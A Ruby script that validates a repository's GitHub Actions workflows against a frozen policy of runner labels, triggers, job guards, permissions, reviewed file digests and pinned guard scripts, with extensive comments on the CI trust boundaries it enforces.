#!/usr/bin/env ruby
# Structural, offline regression guard for Hatsu's workflow runner policy.
require "psych"
require "tmpdir"
require "fileutils"
require "stringio"
require "digest"
require "json"
require "open3"
require "rbconfig"

# Every workflow YAML this script reads is UTF-8 (git, GitHub Actions, this
# repository's own editors). Ruby 2.6's `File.read` otherwise decodes with
# `Encoding.default_external`, which follows the process locale -- under
# `LANG` unset or `C` (macOS's own default outside an interactive shell,
# and some CI images) that is US-ASCII, and a workflow file carrying any
# non-ASCII byte (an em dash, a curly quote) then raises
# `Encoding::InvalidByteSequenceError` on the very first `File.read`, well
# after this script has already announced success on unrelated checks.
# Setting both defaults here, once, makes every `File.read` in this file
# UTF-8 regardless of the calling shell's locale.
Encoding.default_external = Encoding::UTF_8
Encoding.default_internal = Encoding::UTF_8

SAME_REPO_GUARD = "${{ github.repository == 'zheref/hatsu' && github.event.pull_request.head.repo.full_name == github.repository }}"
RUNNER_DEFAULTS = %w[macOS Windows Linux].product(%w[ARM64 X64]).map do |os, arch|
  ["self-hosted", os, arch].freeze
end.freeze
WINDOWS_RUNNER = %w[self-hosted Windows X64].freeze
HOSTED_RUNNER = "ubuntu-latest"

# A pool must have its own selector after GitHub's default labels. Otherwise a
# newly registered runner of the same OS and architecture joins it without a
# preflight (zheref/hatsu#204). The desktop label, when present, precedes the
# pool selector; it is a mode, not a substitute for pool membership.
def approved_runner?(runner)
  return true if runner == HOSTED_RUNNER
  return false unless runner.is_a?(Array)
  return false unless runner.last&.match?(/\Apool-[A-Za-z0-9][A-Za-z0-9._-]*\z/)

  defaults = runner[0, 3]
  return false unless RUNNER_DEFAULTS.include?(defaults)

  runner.length == 4 || (runner.length == 5 && defaults[1] == "Windows" && runner[3] == "desktop")
end
# This constant does DOUBLE DUTY: it is the portable-workflow set (each member
# must run on GitHub-hosted ubuntu-latest) AND the required-PRESENCE list that
# validate_repo checks. pr-readiness.yml is listed because the workflow now
# EXISTS -- it was withheld while the registration landed ahead of the file,
# since naming an absent file fails every pull request from the other direction,
# and that staging is finished.
#
# So: the CHECK this workflow publishes is advisory and sits in no ruleset, but
# the FILE's presence and shape are enforced by a guard that a required check
# runs. Removing it from this list does not "relax" anything -- it stops the
# workflow's deletion being caught at all.
#
# prose-size-check.yml (zheref/hatsu#135) was registered ahead of its file, the
# #80 ordering: step one knew and judged it without requiring it, while it
# shipped inert at templates/; step two installed it and listed it here.
# prose-ambiguity-check.yml (HR-13, the canon prose ratchet lint) landed the
# same way: step one staged it at templates/ in PENDING_HOSTED_WORKFLOWS below
# with its guard step frozen; step two installed it and listed it here.
PORTABLE_HOSTED_WORKFLOWS = %w[plugin-bump-check.yml surface-mirror-check.yml pr-readiness.yml prose-size-check.yml prose-ambiguity-check.yml].freeze

# #659: exactly one installed path per guard while #661 moves the workflow files.
# Resolve only these explicit replacements to the existing policy table keys.
PORTABLE_HOSTED_ALIASES = {
  "plugin-bump-check-pr.yml" => "plugin-bump-check.yml",
  "surface-mirror-check-pr.yml" => "surface-mirror-check.yml",
  "pr-readiness-pr.yml" => "pr-readiness.yml",
  "prose-size-check-pr.yml" => "prose-size-check.yml",
  "prose-ambiguity-check-pr.yml" => "prose-ambiguity-check.yml"
}.freeze

# REGISTERED AHEAD OF ITS FILE, A PERMANENT TIER (docs/GATE-CONFIGURATION.md,
# the new-workflow rule; Chrollo, hanten on #135): a portable, hosted
# pull-request workflow this policy knows and judges wherever it sits, staged
# at templates/<name>, but does not yet require -- `main`'s validator refuses
# any workflow it does not know, so the registration lands first. The pull
# request that installs it moves it to PORTABLE_HOSTED_WORKFLOWS. Empty when
# nothing is pending. Last used by prose-ambiguity-check.yml (HR-13), whose step
# two moved it to the list above.
PENDING_HOSTED_WORKFLOWS = %w[].freeze

# The one non-PR-targeting workflow this policy admits: a push-to-main /
# workflow_dispatch BUILDER that regenerates surfaces/ and opens a PR, never a
# `pull_request_target`/`pull_request_review` job holding a credential over
# PR-controlled content. It is validated by `validate_builder_workflow`, a
# separate and lighter pipeline, because the `.trusted/` split that the three
# PR-targeting workflows below are held to has no PR checkout to defend
# against here — the trust boundary this workflow needs is "never push
# directly to main", not "never trust the PR's own copy of anything".
BUILDER_WORKFLOWS = %w[surface-mirror-regenerate.yml].freeze

# A pull_request job executes PR fixtures with contents: read and no write
# credential. Register the staged template before installing the workflow so
# main's trusted validator knows its exact shape when the second PR lands.
PENDING_UNIT_TEST_WORKFLOWS = %w[].freeze
REQUIRED_UNIT_TEST_WORKFLOWS = %w[unit-tests.yml].freeze
# Freeze the reviewed unit-test forms, including the action-pin migration.
UNIT_TESTS_WORKFLOW_SHA256_BY_TRIGGERS = {
  %w[pull_request] => %w[
    a0dc82c96af76084f26e971584e905644d1808097fc430bedd33e46fee539d94
    01af13953a2715c3822c741927faf969c6a0ebd27c3e8e2974af363229560f3f
  ].freeze,
  %w[pull_request push] => %w[
    66245a56a3752362b63595c08d465a2496aa40f0a011a25d932c5ac1542375ec
    593839dfd54a953ec2a6fbc13fb1b35ad984a9dd02d7f90529aaa0a7f95c8c98
    180abcb2d5257424df916411961f926c4b3df5864f7a613ec86f5c875e3b3f60
    94127e4e27b53d2e30decde48991e447d218206939a063370f7a7c7089fd511d
  ].freeze
}.freeze

# THE CLOSED SET OF WORKFLOWS THIS POLICY KNOWS ABOUT AT ALL. `validate_repo`
# refuses any `.github/workflows/*.yml` whose basename is in neither list,
# rather than letting it fall through unchecked — a new workflow is exactly
# the thing a PR-controlled diff could add to gain a privileged trigger this
# policy never reasoned about, so silence is not an option the fail-closed
# design allows.
# A RELEASE NOTIFIER (zheref/hatsu#595): on `release: published` it mints a
# GitHub App token for zheref/bankai-site alone and sends that repository one
# `source-released` dispatch. It checks out nothing, runs no script from this
# repository and holds no GITHUB_TOKEN permission (`permissions: {}`); its only
# credential is the App's token, whose two secrets live in the GitHub
# Environment RELEASE_ENVIRONMENT (the maintainer's ruling of 2026-12-02 on
# HA-PR-#644). The maintainer restricts that environment to `v*` tags in the
# repository's settings; no file here can set or check that rule. The two-PR
# order is unit-tests.yml's: step one
# registers it in PENDING_RELEASE_WORKFLOWS and stages it at templates/<name>,
# where the self-test judges it as if installed; step two copies that file byte
# for byte to .github/workflows/, moves its name to REQUIRED_RELEASE_WORKFLOWS,
# which makes its absence a refusal, and removes templates/<name>, which
# nothing reads once the file is installed. Frozen to
# reviewed full-file digests: an edit is a new digest reviewed here first.
PENDING_RELEASE_WORKFLOWS = %w[notify-site.yml].freeze
REQUIRED_RELEASE_WORKFLOWS = %w[].freeze
RELEASE_WORKFLOW_SHA256 = {
  "notify-site.yml" => %w[
    8e19e0274a51843e173582338b3614c0a7cd41424ac63072072d7f7ea321b687
  ].freeze
}.freeze
RELEASE_WORKFLOWS = (PENDING_RELEASE_WORKFLOWS + REQUIRED_RELEASE_WORKFLOWS).freeze
# What the notifier's acceptance criteria rest on, each held BY NAME in
# validate_release_workflow so a reviewed digest bump can never widen it in
# silence (QA-17; Nobunaga N1, Phinks P-A1, Feitan on HA-PR-#644): the job's
# wake condition, the environment its secrets come from, the token the mint
# step asks for, and where the one send goes.
RELEASE_JOB_GUARD = "${{ github.repository == 'zheref/hatsu' && github.event.release.draft == false && github.event.release.prerelease == false }}"
# The one GitHub Environment the job may name, as a plain scalar: unquoted,
# untagged, unanchored, on one line. The Jiraiya App's id and key are that
# environment's secrets, never repository secrets, and the maintainer restricts
# it to `v*` tags (a repository setting, docs/GATE-CONFIGURATION.md). A job
# without this line reads repository secrets only, and a job naming another
# environment reads another set under another rule. Either is refused by name
# (Feitan S1 on HA-PR-#644).
RELEASE_ENVIRONMENT = "bankai-site-notify"
RELEASE_MINT_ACTION = "actions/create-github-app-token@"
RELEASE_MINT_WITH = {
  "app-id" => "${{ secrets.JIRAIYA_APP_ID }}",
  "private-key" => "${{ secrets.JIRAIYA_APP_PRIVATE_KEY }}",
  "owner" => "zheref",
  "repositories" => "bankai-site",
  "permission-contents" => "write"
}.freeze
RELEASE_DISPATCH_TARGET = "repos/zheref/bankai-site/dispatches"
RELEASE_CREDENTIAL_STEP = "Require the Jiraiya App credential"
RELEASE_REFUSED_STEP_IF = "${{ failure() && steps.token.outcome == 'failure' }}"
# The structure around them, frozen by name too (Nobunaga N8 on HA-PR-#644): with
# a reviewed digest bump, a GH_HOST in an env:, an extra step handed the token, a
# curl send, a defaults: block, a neutered credential script, another pin of the
# mint action or another shell would otherwise pass every named check. So the
# root and job keys, the four steps in order with their exact keys, each step's
# env: map and shell:, the mint action's exact pin, and each run: script by its
# own sha256 are held here; the whole-file digest stays the outer pin.
RELEASE_ROOT_KEYS = %w[name on permissions concurrency jobs].freeze
RELEASE_JOB_KEYS = %w[if runs-on environment timeout-minutes steps].freeze
RELEASE_MINT_ACTION_PIN = "actions/create-github-app-token@f418cff399f7aef4c2f0ad47e25ca7a6abbdd6fc"
RELEASE_STEPS = [
  { "name" => RELEASE_CREDENTIAL_STEP, "keys" => %w[name env shell run],
    "env" => { "HAS_APP_ID" => "${{ secrets.JIRAIYA_APP_ID != '' }}",
               "HAS_APP_PRIVATE_KEY" => "${{ secrets.JIRAIYA_APP_PRIVATE_KEY != '' }}" },
    "run_sha256" => "0a32db3d544b2a284975ae59be5e32b75b2846fe4f729d9f88daf5d7a4edc826" },
  { "name" => "Mint a token for zheref/bankai-site only", "keys" => %w[name id uses with] },
  { "name" => "Send source-released to zheref/bankai-site", "keys" => %w[name env shell run],
    "env" => { "GH_TOKEN" => "${{ steps.token.outputs.token }}",
               "SOURCE_REPOSITORY" => "${{ github.repository }}",
               "RELEASE_TAG" => "${{ github.event.release.tag_name }}" },
    "run_sha256" => "7e1eec33a5550bb5db88db1cecaa3449c94ad6a4cd456dc216d89dd5cc8238e3" },
  { "name" => "Say the site was not notified when the token was refused", "keys" => %w[name if shell run],
    "run_sha256" => "87b5f3f8371226f0baa81606ae13ce84e3dca68f20871562801c46b57c3a5bad" }
].freeze

PRIVILEGED_WORKFLOWS = (PORTABLE_HOSTED_WORKFLOWS + PENDING_HOSTED_WORKFLOWS + BUILDER_WORKFLOWS).freeze
KNOWN_WORKFLOWS = (PRIVILEGED_WORKFLOWS + PORTABLE_HOSTED_ALIASES.keys +
  PENDING_UNIT_TEST_WORKFLOWS + REQUIRED_UNIT_TEST_WORKFLOWS + RELEASE_WORKFLOWS).freeze

EXPECTED_JOBS = {
  "plugin-bump-check.yml" => "check",
  "surface-mirror-check.yml" => "surface-mirror-check",
  "pr-readiness.yml" => "readiness",
  "surface-mirror-regenerate.yml" => "regenerate",
  "prose-size-check.yml" => "prose-size-check",
  "prose-ambiguity-check.yml" => "canon-lint"
}.freeze

# The job-level same-repository guard each PR-targeting workflow must carry.
#
# TWO-STEP LANDING (maintainer ruling, 2026-09-20; docs/GATE-CONFIGURATION.md).
# The hardened shape — the DRAFT-SKIP CONJUNCTION, paired with `ready_for_review`
# in the trigger types below — is where these three workflows are headed: a
# draft PR has nothing ready to judge, and re-running these jobs on every push
# to a draft spends minutes on a verdict nobody can act on yet. But the LIVE
# workflows are judged on every PR by the TRUSTED copy of this very script
# checked out from `main` (`ruby .trusted/scripts/workflow_runner_policy_check.rb
# --self-test "$PWD"`), and main's copy still expects the bare guard and the
# narrower trigger set. Shipping the hardened shape and this validator's
# acceptance of it in the SAME PR is therefore self-defeating: the PR that
# changes the live files is judged by the OLD validator on `main`, which
# refuses them, so no PR could ever land the two together. The landing is
# split instead: this PR ships a validator that accepts BOTH the bare guard
# and the draft-skip conjunction (and both trigger shapes below), while the
# live `.github/workflows/*.yml` files stay on the bare shape main's
# validator still recognizes; a follow-up PR — once THIS validator is the one
# `main` trusts — flips the live files to the hardened shape.
#
# NOT `"#{SAME_REPO_GUARD} && ..."` — SAME_REPO_GUARD already carries its own
# closing `}}`, so naively appending text after it would put the draft check
# OUTSIDE the `${{ }}` expression: `${{ A }} && B` string-concatenates `A`'s
# rendered "true"/"false" with the literal text " && B" into one non-empty
# string, which is ALWAYS TRUTHY regardless of either operand. The whole
# conjunction has to live inside one `${{ }}` for the `&&` to be evaluated
# rather than concatenated. ALLOWED_JOB_GUARDS therefore holds the two exact
# accepted strings, never a pattern that could admit that bug.
DRAFT_SKIP_GUARD = "${{ github.repository == 'zheref/hatsu' && github.event.pull_request.head.repo.full_name == github.repository && github.event.pull_request.draft == false }}"
ALLOWED_JOB_GUARDS = {
  "plugin-bump-check.yml" => [SAME_REPO_GUARD, DRAFT_SKIP_GUARD].freeze,
  "surface-mirror-check.yml" => [SAME_REPO_GUARD, DRAFT_SKIP_GUARD].freeze,
  "pr-readiness.yml" => [SAME_REPO_GUARD, DRAFT_SKIP_GUARD].freeze,
  # New with the hardened shape, so it never knew the bare guard.
  "prose-size-check.yml" => [DRAFT_SKIP_GUARD].freeze,
  "prose-ambiguity-check.yml" => [DRAFT_SKIP_GUARD].freeze
}.freeze

# `cancel-in-progress` is a PR-GUARD property, not a builder one. A guard
# superseded by a newer push has nothing left worth finishing, so cancelling
# it is free; a REGENERATION superseded mid-run could leave `surfaces/` half
# written when the `git status --porcelain` check below runs, so it is
# FORBIDDEN there instead — the second push queues behind the first rather
# than racing it.
CANCEL_IN_PROGRESS_REQUIRED = %w[plugin-bump-check.yml surface-mirror-check.yml prose-size-check.yml prose-ambiguity-check.yml].freeze
CANCEL_IN_PROGRESS_FORBIDDEN = %w[surface-mirror-regenerate.yml].freeze
READINESS_CONCURRENCY_GROUP = 'pr-readiness-${{ github.event.pull_request.number }}'.freeze

# REGENERATE_PATHS is the exact `paths:` filter surface-mirror-regenerate.yml's
# `push` trigger is held to — the ONLY place in either workflow a `paths:`
# filter is still permitted (Hatsu 0.44.0, zheref/hatsu#97): a `push` trigger
# only BUILDS, it is never a merge gate, so a path it misses costs a delayed
# regeneration rather than a deadlocked required check. `.claude-plugin/**` IS
# an input (the stamp source, and the manifest --manifest renders into every
# mirror); `surfaces/**` is NOT (it is the GENERATED OUTPUT this workflow
# itself writes, never an input to wake on — see the workflow's own comment).
REGENERATE_GUARD_PATH = ".github/workflows/surface-mirror-check.yml".freeze
REGENERATE_RENAMED_GUARD_PATH = ".github/workflows/#{PORTABLE_HOSTED_ALIASES.key(File.basename(REGENERATE_GUARD_PATH))}".freeze
REGENERATE_PATHS = %W[
  claude/**
  .claude-plugin/**
  contracts/**
  hooks/**
  nen/**
  scripts/surface_*
  templates/**
  #{REGENERATE_GUARD_PATH}
].freeze

# Per-(workflow, event) expected `paths:` filter. A workflow/event pair absent
# here carries NO `paths:` key at all (see the trigger loop in
# `validate_workflow`) — FORBIDDEN, not merely unchecked. plugin-bump-check.yml,
# surface-mirror-check.yml and pr-readiness.yml are all REQUIRED contexts on
# `main` (or meant to become one), and a required context that carries a
# `paths:` filter never reports at all on a PR whose diff misses every listed
# path — not a false negative, a deadlock. So all three PR guards are
# deliberately absent from this map; only a `push`-triggered BUILDER
# (surface-mirror-regenerate.yml) may carry one, validated separately below.
EXPECTED_PATHS = {}.freeze
# Each workflow declares its EXACT trigger set as a map of event => types. This
# replaced a single hardcoded `pull_request_target` key on the maintainer's
# ruling of 2026-09-19. The shape is still exactly enumerated and still frozen --
# what changed is that a workflow may now name MORE THAN ONE event, not that any
# event is accepted.
#
# WHY THE READINESS WORKFLOW NEEDS MORE THAN ONE. Three of the five conjuncts
# `nen pr ready` evaluates change on events `pull_request_target` cannot see:
# CON-32(a) when a check completes, CON-32(b)/CON-16 when a review lands, and
# CON-32(d) when a thread resolves. With only `pull_request_target`, the verdict
# is computed at push time -- while checks are still pending -- and never
# recomputed, so the `ready` transition is essentially never published and the
# signal reads not-ready almost always. Found by the automated reviewer on #80.
#
# EVERY EVENT HERE CARRIES `github.event.pull_request`, which is what lets all
# three share one byte-compared SAME_REPO_GUARD. `check_suite` does NOT -- its
# payload carries `check_suite.pull_requests[]` instead -- so admitting it would
# need a second, weaker job guard, and it is deliberately NOT admitted here.
# TWO SHAPES, BOTH ACCEPTED (see ALLOWED_JOB_GUARDS above for why). BASE_TYPES
# is exactly what `main`'s trusted validator still expects today. HARDENED_TYPES
# adds `ready_for_review`, which is what re-fires each PR guard/readiness job
# the instant a draft's flag clears — paired with the draft-skip conjunction,
# which otherwise leaves a just-undrafted PR waiting for its NEXT push or
# review event before any of these jobs runs again. A workflow may carry
# EITHER shape for a given event's `types:` (and independently of which job-if
# guard it carries — the follow-up PR that flips the live files is free to
# move either one first).
BASE_TYPES = {
  "plugin-bump-check.yml" => {
    "pull_request_target" => %w[opened synchronize reopened edited]
  },
  "surface-mirror-check.yml" => {
    "pull_request_target" => %w[opened synchronize reopened]
  },
  "pr-readiness.yml" => {
    # No `edited`: the verdict reads checks, rounds and threads, and none of
    # those changes when the body or title is edited.
    # `review_requested` / `review_request_removed` are CON-32(b) inputs in their
    # own right: the gate distinguishes a round in flight from one that is owed.
    "pull_request_target" => %w[opened synchronize reopened review_requested review_request_removed],
    # CON-32(b) / CON-16 -- a reviewer round landing, changing or being dismissed.
    "pull_request_review" => %w[submitted edited dismissed]
  },
  # Hardened from the start, so both maps carry the one shape. No `edited`:
  # the guard reads files, never the body or the title.
  "prose-size-check.yml" => {
    "pull_request_target" => %w[opened synchronize reopened ready_for_review]
  },
  "prose-ambiguity-check.yml" => {
    "pull_request_target" => %w[opened synchronize reopened ready_for_review]
  }
}.freeze
HARDENED_TYPES = {
  "plugin-bump-check.yml" => {
    "pull_request_target" => %w[opened synchronize reopened edited ready_for_review]
  },
  "surface-mirror-check.yml" => {
    "pull_request_target" => %w[opened synchronize reopened ready_for_review]
  },
  "pr-readiness.yml" => {
    "pull_request_target" => %w[opened synchronize reopened review_requested review_request_removed ready_for_review],
    "pull_request_review" => %w[submitted edited dismissed]
  },
  "prose-size-check.yml" => {
    "pull_request_target" => %w[opened synchronize reopened ready_for_review]
  },
  "prose-ambiguity-check.yml" => {
    "pull_request_target" => %w[opened synchronize reopened ready_for_review]
  }
}.freeze
# The event SET (the keys of either shape's map) is identical between
# BASE_TYPES and HARDENED_TYPES for every workflow -- only a `types:` array
# inside an already-admitted event ever differs between the two shapes -- so
# either constant would do for deriving the expected event set; HARDENED_TYPES
# is used for that below purely because it is declared last.
ALLOWED_TYPE_SHAPES = HARDENED_TYPES.keys.each_with_object({}) do |file, memo|
  memo[file] = [BASE_TYPES.fetch(file), HARDENED_TYPES.fetch(file)]
end.freeze

# The only events a privileged job in this repository may be triggered by.
# During the migration each job may use either PR event with its exact types.
# `pull_request_review_thread` was admitted here briefly and REMOVED: it is a
# webhook event, not an Actions trigger, so a workflow naming it cannot register.
# Confirmed against GitHub's event reference after the automated reviewer flagged
# it on #78. CON-32(d) -- thread resolution -- therefore has NO trigger available
# and its staleness is a named limitation rather than an oversight.
ALLOWED_TRIGGERS = %w[pull_request_target pull_request pull_request_review].freeze
PULL_REQUEST_READ_PERMISSIONS = {
  "plugin-bump-check.yml" => %w[pull-requests],
  "pr-readiness.yml" => %w[actions pull-requests]
}.freeze
# WHEN the exact-head check run is created. `:start` opens it `in_progress` and
# PATCHes a conclusion at the end -- right for a guard whose job IS the verdict.
# `:end` creates it once, already completed, AFTER the work.
#
# The readiness workflow must be `:end`, and the reason is a soundness bug rather
# than a preference. Its check is created green, so under `:start` it is a
# REPORTED GREEN CHECK while `nen pr ready` runs -- and CON-32(a) passes on a
# non-empty all-green rollup while FAILING on an empty one. On a pull request
# with no other checks, the gate would therefore read `ready` BECAUSE OF THIS
# CHECK'S OWN EXISTENCE. `--exclude-run` does not save it: an API-created check
# run is attached to an arbitrary check suite, which is why the check is created
# green in the first place. Evaluating before the check exists is the only
# ordering that is sound in both directions.
CHECK_CREATION = {
  "plugin-bump-check.yml" => :start,
  "surface-mirror-check.yml" => :start,
  "pr-readiness.yml" => :end,
  "prose-size-check.yml" => :start,
  "prose-ambiguity-check.yml" => :start
}.freeze

EXPECTED_STEPS = {
  "plugin-bump-check.yml" => [
    "Start required check on the exact PR head",
    "Checkout PR head (data only — nothing from here is executed)",
    "Checkout guard code from the trusted workflow revision",
    "Enforce workflow runner policy from trusted workflow revision",
    "Assert the guard script keeps its exec bit in-tree",
    "Compute changed files + base .claude-plugin/plugin.json (API — no git credential)",
    "Write PR body to file",
    "Plugin-bump guard check",
    "Finish required check on the exact PR head"
  ],
  "surface-mirror-check.yml" => [
    "Start check on the exact PR head",
    "Checkout PR head (data only — nothing from here is executed)",
    "Checkout guard code from the trusted workflow revision",
    "Enforce workflow runner policy from trusted workflow revision",
    "Assert the guard script keeps its exec bit in-tree",
    "Read the pinned nen ref from trusted nen/contract.json",
    "Bootstrap nen at the trusted pinned ref (checksum-verified, two steps, never a pipe)",
    "Verify the nen binary against trusted nen/contract.json's sha256",
    "Surface-mirror drift check",
    "Canon data contracts check",
    "Direct matrix drift check",
    "Redaction guard fixture",
    "Finish check on the exact PR head"
  ],
  # No "Assert the guard script keeps its exec bit in-tree": this workflow runs
  # no in-repo guard script. Its executable is the checksum-verified nen binary,
  # pinned from the TRUSTED contract, so the exec-bit assertion has no subject.
  "pr-readiness.yml" => [
    "Checkout PR head (data only — nothing from here is executed)",
    "Checkout guard code from the trusted workflow revision",
    "Enforce workflow runner policy from trusted workflow revision",
    "Read the pinned nen ref from trusted nen/contract.json",
    "Bootstrap nen at the trusted pinned ref (checksum-verified, two steps, never a pipe)",
    # zheref/hatsu#230. Hatsu's own form only: tenkai's rendered form carries
    # none (ALLOWED_STEP_SHAPES admits that shape beside this one).
    "Verify the nen binary against trusted nen/contract.json's sha256",
    # No freshness step: the verdict's `--require-head "$EVENT_HEAD"` pins the
    # judgement to the event head and exits 8 on a mismatch, which is what that
    # step only approximated (zheref/hatsu#160). The verdict and Publish steps
    # are FROZEN below, so the pin cannot be dropped with the step.
    "Readiness verdict",
    "Publish the check on the exact PR head"
  ],
  "surface-mirror-regenerate.yml" => [
    "Checkout main",
    "Read the pinned nen ref from nen/contract.json",
    "Bootstrap nen at the pinned ref (checksum-verified, two steps, never a pipe)",
    "Verify the nen binary against nen/contract.json's sha256",
    "Regenerate every surface",
    "Detect drift",
    "Verify the regenerated tree passes its own drift check",
    "Open a pull request with the regenerated mirrors",
    "Delete the branch when the pull request could not be opened"
  ],
  # No exec-bit step: the guard runs as `sh "$guard"`, so the bit has no
  # subject, as in pr-readiness.yml.
  "prose-size-check.yml" => [
    "Start check on the exact PR head",
    "Checkout PR head (data only — nothing from here is executed)",
    "Checkout guard code from the trusted workflow revision",
    "Enforce workflow runner policy from trusted workflow revision",
    "Prose size guard",
    "Finish check on the exact PR head"
  ],
  # prose-size-check.yml's shape, its guard step the canon prose lint (HR-13).
  "prose-ambiguity-check.yml" => [
    "Start check on the exact PR head",
    "Checkout PR head (data only — nothing from here is executed)",
    "Checkout guard code from the trusted workflow revision",
    "Set up Node for the canon prose lint",
    "Enforce workflow runner policy from trusted workflow revision",
    "Canon prose lint",
    "Finish check on the exact PR head"
  ]
}.freeze

# THE PROSE-DIET GUARD, ON EVERY PULL REQUEST (zheref/hatsu#135). hanten/
# SKILL.md reached main over its ceiling because scripts/prose_size_check.sh
# ran only by hand and in its focused lane. prose-size-check.yml runs the
# TRUSTED revision's guard against the pull request's checkout as its root,
# its output fenced by `::stop-commands::` because file names come from the
# PR's tree; an offender fails the check, named by the guard with its size and
# ceiling. The step is FROZEN, so its one admitted form is this one. Its fence
# token must be a fresh one: a failed `openssl` would otherwise leave a token
# anyone can predict, so the step refuses to measure without one (Feitan,
# hanten on #135).
PROSE_WORKFLOW = "prose-size-check.yml"
PROSE_GUARD_STEP = "Prose size guard"
TRAILER_GUARD_STEP = "Forbidden commit trailer guard"
TRAILER_FROZEN_GUARD = {
  "env" => { "BASE_SHA" => "${{ github.event.pull_request.base.sha }}" },
  "shell" => "bash",
  "run" => <<~'RUN'.strip
    set -euo pipefail
    guard=.trusted/scripts/branch_authorship_check.sh
    [ -f "$guard" ] && [ -f .trusted/nen/workflow.json ] || { echo "::error::trusted forbidden trailer guard or configuration is missing"; exit 1; }
    sh "$guard" --repo "$PWD" --base "$BASE_SHA" --forbid-trailers-from .trusted/nen/workflow.json --forbidden-only
  RUN
}.freeze
PROSE_FROZEN_GUARD = {
  "shell" => "bash",
  "run" => <<~'RUN'.strip
    set -uo pipefail
    guard=.trusted/scripts/prose_size_check.sh
    [ -f "$guard" ] || { echo "::error::trusted workflow revision has no scripts/prose_size_check.sh"; exit 1; }
    stop="stop_$(openssl rand -hex 16)" || stop=""
    [[ "$stop" =~ ^stop_[0-9a-f]{32}$ ]] || { echo "::error::could not draw a fresh token to fence the guard's output; nothing was measured."; exit 1; }
    code=0
    echo "::stop-commands::${stop}"
    sh "$guard" --headroom "$PWD" 2>&1 || code=$?
    printf '\n::%s::\n' "$stop"
    case "$code" in
      0) echo "every measured file is within its prose ceiling." ;;
      1)
        echo "::error::a file is over its prose ceiling, or could not be measured; each offender is named above, an OVER row with its size and ceiling. Diet the file; ceilings are not raised (zheref/hatsu#119)."
        exit 1
        ;;
      *)
        echo "::error::the prose guard could not run (exit ${code}), a wiring refusal: scripts/prose_size_check.sh's header names every cause. See its output above."
        exit 1
        ;;
    esac
  RUN
}.freeze

# THE CANON PROSE LINT, ON EVERY PULL REQUEST (HR-13). The trusted revision's
# scripts/prose_ambiguity_check.mts reads the pull request's checkout as its
# root against the trusted contracts/prose.lint.json, its output fenced by
# `::stop-commands::` with a fresh token because file names and quoted text come
# from the PR's tree; a finding outside the baseline, a stale baseline row, a
# row grown over the trusted revision's baseline (--base-baseline, so the CI
# form refuses growth without a merge base) or a wiring refusal fails the check.
# Step one of #496 admits the exact Node and Nen forms together. The live
# workflow stays on Node until this validator merges on main; step two then
# installs Nen and removes the old form. Each form selects its entire step set.
CANON_LINT_WORKFLOW = "prose-ambiguity-check.yml"
CANON_LINT_STEP = "Canon prose lint"
CANON_LINT_NODE_STEP = "Set up Node for the canon prose lint"
# Pinned by full commit SHA (SEC-14). The job holds checks: write, so this
# setup action is admitted at this SHA only, for v7.1.0.
CANON_LINT_NODE_USES = "actions/setup-node@949feb2413d6458794dcd2491c4babbbce0c15c1"
CANON_LINT_FROZEN_NODE = {
  "uses" => CANON_LINT_NODE_USES,
  "with" => {
    "node-version" => "24",
    "package-manager-cache" => "false"
  }
}.freeze
CANON_LINT_FROZEN_GUARD = {
  "shell" => "bash",
  "run" => <<~'RUN'.strip
    set -uo pipefail
    guard=.trusted/scripts/prose_ambiguity_check.mts
    rules=.trusted/contracts/prose.lint.json
    base=.trusted/contracts/prose.lint.baseline.json
    [ -f "$guard" ] && [ -f "$rules" ] && [ -f "$base" ] || { echo "::error::trusted workflow revision has no scripts/prose_ambiguity_check.mts, contracts/prose.lint.json or contracts/prose.lint.baseline.json"; exit 1; }
    stop="stop_$(openssl rand -hex 16)" || stop=""
    [[ "$stop" =~ ^stop_[0-9a-f]{32}$ ]] || { echo "::error::could not draw a fresh token to fence the lint's output; nothing was read."; exit 1; }
    code=0
    echo "::stop-commands::${stop}"
    node "$guard" --root "$PWD" --rules "$PWD/$rules" --base-baseline "$PWD/$base" 2>&1 || code=$?
    printf '\n::%s::\n' "$stop"
    case "$code" in
      0) echo "no canon prose finding outside the baseline." ;;
      1)
        echo "::error::a canon prose finding outside contracts/prose.lint.baseline.json, a stale baseline row, or a row grown over the base revision's baseline; each is named above. Fix the prose or remove the stale row; the baseline never grows (HR-13)."
        exit 1
        ;;
      *)
        echo "::error::the canon prose lint could not run (exit ${code}), a wiring refusal: scripts/prose_ambiguity_check.mts's header names every cause. See its output above."
        exit 1
        ;;
    esac
  RUN
}.freeze

# The next form preserves the trusted rules, shrink-only baseline and output
# fence, using only the binary checked against the trusted contract below.
CANON_LINT_NEN_GUARD = {
  "env" => { "NEN_BIN" => "${{ steps.nen.outputs.bin }}" },
  "shell" => "bash",
  "run" => <<~'RUN'.strip
    set -uo pipefail
    [ -x "$NEN_BIN" ] || { echo "::error::no bootstrapped nen binary at '${NEN_BIN}'."; exit 1; }
    rules=.trusted/contracts/prose.lint.json
    base=.trusted/contracts/prose.lint.baseline.json
    [ -f "$rules" ] && [ -f "$base" ] || { echo "::error::trusted canon prose rules or baseline is missing."; exit 1; }
    stop="stop_$(openssl rand -hex 16)" || stop=""
    [[ "$stop" =~ ^stop_[0-9a-f]{32}$ ]] || { echo "::error::could not draw a fresh token to fence the lint's output; nothing was read."; exit 1; }
    code=0
    echo "::stop-commands::${stop}"
    "$NEN_BIN" canon lint --root "$PWD" --rules "$PWD/$rules" --baseline contracts/prose.lint.baseline.json --base-baseline "$PWD/$base" --skill-paths 'claude/skills/*/SKILL.md,claude/agents/*.md,claude/rules/*.md' 2>&1 || code=$?
    printf '\n::%s::\n' "$stop"
    case "$code" in
      0) echo "no canon prose finding outside the baseline." ;;
      1)
        echo "::error::a canon prose finding outside contracts/prose.lint.baseline.json, a stale baseline row, or a row grown over the base revision's baseline; each is named above. Fix the prose or remove the stale row; the baseline never grows (HR-13)."
        exit 1
        ;;
      *)
        echo "::error::the canon prose lint could not run (exit ${code}), a wiring refusal. See its output above."
        exit 1
        ;;
    esac
  RUN
}.freeze

# ONE STEP SHAPE EACH, FROZEN, after the two-step landing (docs/GATE-
# CONFIGURATION.md, 2026-09-20): step one (zheref/hatsu#193) taught `main`'s
# trusted copy of this validator the next shapes beside the current ones; step
# two flipped the live workflows and narrowed this table back to one shape.
#
# pr-readiness.yml (zheref/hatsu#160): the bespoke freshness step is gone,
# because `nen pr ready --require-head` pins the judgement to the event head and
# exits 8 on a mismatch -- closing the window the step only approximated. Its
# guarantee lives in the verdict step, so the verdict and Publish steps are
# admitted ONLY in the exact, frozen forms below (READINESS_FROZEN_VERDICT,
# READINESS_FROZEN_PUBLISH): a verdict without the flags fails the guard.
#
